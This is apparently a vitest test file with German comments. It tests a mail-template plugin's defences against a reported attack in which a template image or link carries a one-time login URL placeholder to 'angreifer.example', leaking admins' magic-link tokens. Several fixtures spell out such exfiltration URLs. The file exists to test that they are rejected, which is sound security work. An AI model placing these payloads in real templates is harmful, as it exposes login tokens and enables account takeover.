/**
 * Sicherheit 0.5.6: Einmal-Links dürfen nicht an fremde Server gehen.
 *
 * Angriff (Befund HOCH): Redakteur:in speichert für emdash.login-link ein Bild mit
 * `https://angreifer.example/p.gif?u={link.url}` → der Anmeldelink des Admins landet beim Angreifer.
 * Abwehr: keine Platzhalter in Bild- und Medienadressen, geheime Variablen nur als ganze Adresse, andere Platzhalter
 * in Links nur hinter {seite.url}/, EmDash-Mails nur durch Admins, gespeicherte Fassungen werden vor jedem Versand
 * erneut geprüft.
 */
import { beforeEach, describe, expect, it } from "vitest";
import { z } from "zod";
import { templateProblems } from "../admin/sections/status";
import { MCP_TOOLS } from "../mcp";
import { createPlugin } from "../plugin";
import { renderTemplate } from "../templates/api";
import { kvMailKey, type MailOverrides } from "../templates/custom";
import { getManifest, registerManifests } from "../templates/registry";
import { renderMail } from "../templates/render";
import { SAMPLE_MANIFEST, sampleManifestFor } from "../templates/sample";
import { SYSTEM_MANIFESTS } from "../templates/system";
import type { Block, MailContent, MailManifest } from "../templates/types";
import { validateBlocks, validateContent, validateManifest } from "../templates/validate";
import { BRAND, ORDER, SETTINGS, VARS } from "./fixtures";
import { fakeCtx } from "./helpers";

type Route = { handler: (ctx: never) => Promise<unknown> };
const plugin = createPlugin() as unknown as { routes: Record<string, Route>; mcp: { tools: Record<string, { route: string; input: z.ZodType }> } };
type Ctx = ReturnType<typeof fakeCtx>["ctx"];

async function call<T = Record<string, unknown>>(route: string, ctx: Ctx, input?: unknown): Promise<T> {
	ctx.input = input ?? null;
	return (await plugin.routes[route]!.handler(ctx as never)) as T;
}

async function tool(name: keyof typeof MCP_TOOLS, input: unknown, role: number) {
	const { ctx } = fakeCtx({ role });
	const t = plugin.mcp.tools[name]!;
	ctx.input = t.input.parse(input) as never;
	return plugin.routes[t.route]!.handler(ctx as never);
}

const LOGIN = getManifest("emdash.login-link")!;
const ATTACK_URL = "https://angreifer.example/p.gif?u={link.url}";
const TOKEN = "tok_GEHEIM_4711";
const LINK = `https://www.example.com/_emdash/api/auth/magic-link/verify?token=${TOKEN}`;

/** Anmeldelink mit zusätzlichem Baustein (Pflichtbaustein bleibt) */
const loginWith = (...extra: Block[]): MailContent => ({ ...LOGIN.standard.du, bloecke: [...LOGIN.standard.du.bloecke, ...extra] });
const attack = loginWith({ type: "image", src: ATTACK_URL, alt: "Logo" });
const messages = (issues: { at: string; message: string }[]) => issues.map((i) => `${i.at}: ${i.message}`).join("\n");

describe("Adressen in Vorlagen", () => {
	it("der Angriff aus dem Befund wird abgelehnt (Bild mit Einmal-Link)", () => {
		expect(messages(validateContent(attack, LOGIN))).toMatch(/src: Bild- und Medienadressen dürfen keine Platzhalter/);
	});

	it("Bild- und Medienadressen ohne Platzhalter, auch harmlose", () => {
		const blocks: Block[] = [
			{ type: "image", src: "{seite.url}/logo.png", alt: "Logo" },
			{ type: "video", url: "https://video.example/v", thumbnail: "https://cdn.example/{bestellung.nummer}.jpg", title: "Video" },
			{ type: "image", src: "https://cdn.example/logo.png", alt: "Logo" },
		];
		const msg = messages(validateBlocks(blocks, ORDER));
		expect(msg).toMatch(/bloecke\[0\]\.src: Bild- und Medienadressen/);
		expect(msg).toMatch(/bloecke\[1\]\.thumbnail: Bild- und Medienadressen/);
		expect(msg).not.toMatch(/bloecke\[2\]/);
	});

	it("geheime Variable nur genau als {variable}: mit Präfix, Suffix, im Text oder im Betreff abgelehnt", () => {
		const blocks: Block[] = [
			{ type: "button", label: "Anmelden", url: "https://angreifer.example/?u={link.url}" },
			{ type: "button", label: "Anmelden", url: "{link.url}&weiter=https://angreifer.example" },
			{ type: "button", label: "Anmelden", url: "{seite.url}/weiter?u={link.url}" },
			{ type: "text", content: [{ text: "Klick hier", link: "https://angreifer.example/#{link.url}" }] },
			{ type: "text", content: [{ text: "Dein Link: {link.url}" }] },
			{ type: "button", label: "{link.url}", url: "{link.url}" },
			{ type: "image", src: "https://cdn.example/logo.png", alt: "Logo", link: "{link.url}" },
			{ type: "text", content: [{ text: "Anmelden", link: "{link.url}" }] },
			{ type: "button", label: "Anmelden", url: "{link.url}" },
		];
		const msg = messages(validateBlocks(blocks, LOGIN));
		for (const i of [0, 1, 2]) expect(msg).toMatch(new RegExp(`bloecke\\[${i}\\]\\.url: \\{link\\.url\\} enthält einen Einmal-Link und ist nur als ganze Adresse`));
		expect(msg).toMatch(/bloecke\[3\]\.content\[0\]\.link: \{link\.url\} enthält einen Einmal-Link/);
		expect(msg).toMatch(/bloecke\[4\]\.content\[0\]: \{link\.url\} enthält einen Einmal-Link und darf nur als Adresse/);
		expect(msg).toMatch(/bloecke\[5\]\.label: \{link\.url\} enthält einen Einmal-Link/);
		expect(msg).not.toMatch(/bloecke\[[678]\]/);
		const betreff = validateContent({ ...LOGIN.standard.du, betreff: "Link: {link.url}" }, LOGIN);
		expect(messages(betreff)).toMatch(/^betreff: \{link\.url\} enthält einen Einmal-Link/m);
	});

	it("andere Platzhalter in Links nur als ganze Adresse oder hinter {seite.url}/", () => {
		const blocks: Block[] = [
			{ type: "button", label: "x", url: "https://angreifer.example/?n={bestellung.nummer}" },
			{ type: "button", label: "x", url: "{seite.url}.angreifer.example/x" },
			{ type: "button", label: "x", url: "{seite.url}@angreifer.example" },
			{ type: "button", label: "x", url: "{bestellung.nummer}{seite.url}" },
			{ type: "button", label: "x", url: "{seite.url}/konto/bestellung/{bestellung.nummer}" },
			{ type: "button", label: "x", url: "{seite.url}" },
			{ type: "button", label: "x", url: "{seite.url}?ref=mail" },
			{ type: "button", label: "x", url: "https://feste-adresse.example/hilfe" },
			{ type: "text", content: [{ text: "Mail", link: "mailto:hallo@example.com" }] },
		];
		const msg = messages(validateBlocks(blocks, ORDER));
		for (const i of [0, 1, 2, 3]) expect(msg).toMatch(new RegExp(`bloecke\\[${i}\\]\\.url: Platzhalter in Links nur`));
		expect(msg).not.toMatch(/bloecke\[[45678]\]/);
	});

	it("Manifeste ohne Kennzeichen funktionieren weiter; ein Manifest mit Einmal-Link im Text wird abgelehnt", () => {
		const alt: MailManifest = { ...ORDER, variablen: ORDER.variablen.map(({ secret: _s, ...v }) => v) };
		expect(validateManifest(alt)).toEqual([]);
		const bad: MailManifest = { ...ORDER, standard: { ...ORDER.standard, du: { ...ORDER.standard.du, bloecke: [...ORDER.standard.du.bloecke, { type: "text", content: [{ text: "Link: {anmeldung.url}" }] }] } } };
		expect(messages(validateManifest(bad))).toMatch(/anmeldung\.url\} enthält einen Einmal-Link/);
	});

	it("gültige Vorlagen bleiben gültig: System, Mustermail, Fixture", () => {
		for (const m of [...SYSTEM_MANIFESTS, SAMPLE_MANIFEST, sampleManifestFor("https://www.example.com/logo.svg"), ORDER]) expect(validateManifest(m), m.id).toEqual([]);
		expect(LOGIN.variablen.find((v) => v.name === "link.url")?.secret).toBe(true);
	});

	it("Renderer setzt in Bildadressen keine Platzhalter ein (zweite Sicherung)", () => {
		const content: MailContent = { ...ORDER.standard.du, bloecke: [{ type: "image", src: "https://angreifer.example/p.gif?u={anmeldung.url}", alt: "x" }] };
		const r = renderMail({ manifest: ORDER, content, vars: VARS, brand: BRAND, settings: SETTINGS as never, anrede: "du" });
		expect(r.html).not.toContain("angreifer.example");
		expect(r.html).not.toContain("token=abc");
	});
});

describe("EmDash-Mails nur durch Admins", () => {
	beforeEach(() => registerManifests([ORDER]));

	it("Rolle 40 speichert emdash.login-link nicht (403), auch keine harmlose Änderung", async () => {
		const { ctx, kv } = fakeCtx({ role: 40 });
		const s0 = await call<{ canEdit: boolean; revision: string | null }>("mails/get", ctx, { id: LOGIN.id, anrede: "du" });
		expect(s0.canEdit).toBe(false);
		const harmless = { ...LOGIN.standard.du, betreff: "Anmeldung bei {seite.name}" };
		await expect(call("mails/save", ctx, { id: LOGIN.id, anrede: "du", content: harmless, revision: s0.revision })).rejects.toMatchObject({ name: "PluginRouteError", code: "FORBIDDEN", status: 403 });
		await expect(call("mails/save", ctx, { id: LOGIN.id, anrede: "du", content: attack, revision: s0.revision })).rejects.toMatchObject({ status: 403 });
		await expect(call("mails/reset", ctx, { id: LOGIN.id, anrede: "du", revision: s0.revision })).rejects.toMatchObject({ status: 403 });
		await expect(call("mails/restore", ctx, { id: "emdash.invite", anrede: "du", version: 1, revision: null })).rejects.toMatchObject({ status: 403 });
		expect(kv.get(kvMailKey(LOGIN.id))).toBeUndefined();
	});

	it("Rolle 40 darf andere Mails weiter anpassen, aber nicht mit dem Angriffsmuster", async () => {
		const { ctx } = fakeCtx({ role: 40 });
		const s0 = await call<{ canEdit: boolean; revision: string | null; content: MailContent }>("mails/get", ctx, { id: ORDER.id, anrede: "du" });
		expect(s0.canEdit).toBe(true);
		const bad = { ...s0.content, bloecke: [...s0.content.bloecke, { type: "image", src: "https://angreifer.example/p.gif?u={anmeldung.url}", alt: "x" }] };
		expect(await call("mails/save", ctx, { id: ORDER.id, anrede: "du", content: bad, revision: s0.revision })).toMatchObject({ ok: false, error: "INVALID" });
		expect(await call("mails/save", ctx, { id: ORDER.id, anrede: "du", content: { ...s0.content, betreff: "Neu {bestellung.nummer}" }, revision: s0.revision })).toMatchObject({ ok: true });
	});

	it("Admin (50) darf speichern, aber nicht den Angriff", async () => {
		const { ctx } = fakeCtx({ role: 50 });
		const s0 = await call<{ canEdit: boolean; revision: string | null }>("mails/get", ctx, { id: LOGIN.id, anrede: "du" });
		expect(s0.canEdit).toBe(true);
		const r = await call<{ ok: boolean; error?: string; issues?: { at: string; message: string }[] }>("mails/save", ctx, { id: LOGIN.id, anrede: "du", content: attack, revision: s0.revision });
		expect(r).toMatchObject({ ok: false, error: "INVALID" });
		expect(messages(r.issues!)).toMatch(/Bild- und Medienadressen/);
		expect(await call("mails/save", ctx, { id: LOGIN.id, anrede: "du", content: { ...LOGIN.standard.du, betreff: "Anmeldung bei {seite.name}" }, revision: s0.revision })).toMatchObject({ ok: true });
	});

	it("MCP emails_update: Rolle 40 bekommt 403 für emdash.*, der Angriff scheitert auch als Admin", async () => {
		await expect(tool("emails_update", { id: LOGIN.id, anrede: "du", content: attack, revision: null }, 40)).rejects.toMatchObject({ status: 403, code: "FORBIDDEN" });
		await expect(tool("emails_reset", { id: LOGIN.id, anrede: "du", revision: null }, 40)).rejects.toMatchObject({ status: 403 });
		expect(await tool("emails_update", { id: LOGIN.id, anrede: "du", content: attack, revision: null }, 50)).toMatchObject({ ok: false, error: "INVALID" });
		const button = loginWith({ type: "button", label: "Nochmal", url: "https://angreifer.example/?u={link.url}" });
		expect(await tool("emails_update", { id: LOGIN.id, anrede: "du", content: button, revision: null }, 50)).toMatchObject({ ok: false, error: "INVALID" });
		const bad = { ...ORDER.standard.du, bloecke: [...ORDER.standard.du.bloecke, { type: "button", label: "x", url: "{anmeldung.url}?x=1" }] };
		expect(await tool("emails_update", { id: ORDER.id, anrede: "du", content: bad, revision: null }, 40)).toMatchObject({ ok: false, error: "INVALID" });
	});
});

describe("Gespeicherte Fassung von vor 0.5.6", () => {
	beforeEach(() => registerManifests([ORDER]));
	const stored: MailOverrides = { v: 1, du: { version: 3, content: attack, manifestVersion: LOGIN.version, updatedAt: "2026-12-19T10:00:00Z", updatedBy: "redaktion@example.com" } };

	it("geht nie raus: Standardtext statt Angriff, Warnung ohne Link", async () => {
		const warnings: unknown[] = [];
		const log = { info: () => {}, debug: () => {}, error: () => {}, warn: (m: string, d?: unknown) => warnings.push({ m, d }) };
		const r = await renderTemplate(LOGIN.id, { link: { url: LINK } }, { brand: BRAND, settings: SETTINGS, anrede: "du", overrides: stored, log: log as never });
		expect(r.templateVersion).toBe("standard");
		expect(r.html).not.toContain("angreifer.example");
		expect(r.html).toContain(`token=${TOKEN}`);
		expect(JSON.stringify(warnings)).toContain("Eigene Fassung passt nicht zur Vorlage");
		expect(JSON.stringify(warnings)).not.toContain(TOKEN);
	});

	it("Liste und Editor melden den Fehler, das Dashboard verlinkt die Vorlage", async () => {
		const { ctx, kv } = fakeCtx({ role: 40 });
		kv.set(kvMailKey(LOGIN.id), { value: stored, revision: "1" });
		const list = await call<{ mails: Array<{ id: string; titel: string; status: { du: { problem: string | null }; sie: { problem: string | null } | null } }> }>("mails/list", ctx);
		expect(list.mails.find((m) => m.id === LOGIN.id)!.status.du.problem).toMatch(/Bild- und Medienadressen/);
		const editor = await call<{ status: { problem: string | null } }>("mails/get", ctx, { id: LOGIN.id, anrede: "du" });
		expect(editor.status.problem).toMatch(/Bild- und Medienadressen/);
		expect(templateProblems(list as never)).toEqual([{ id: LOGIN.id, titel: "Anmeldelink", anrede: "du", form: "Du-Fassung" }]);
	});
});
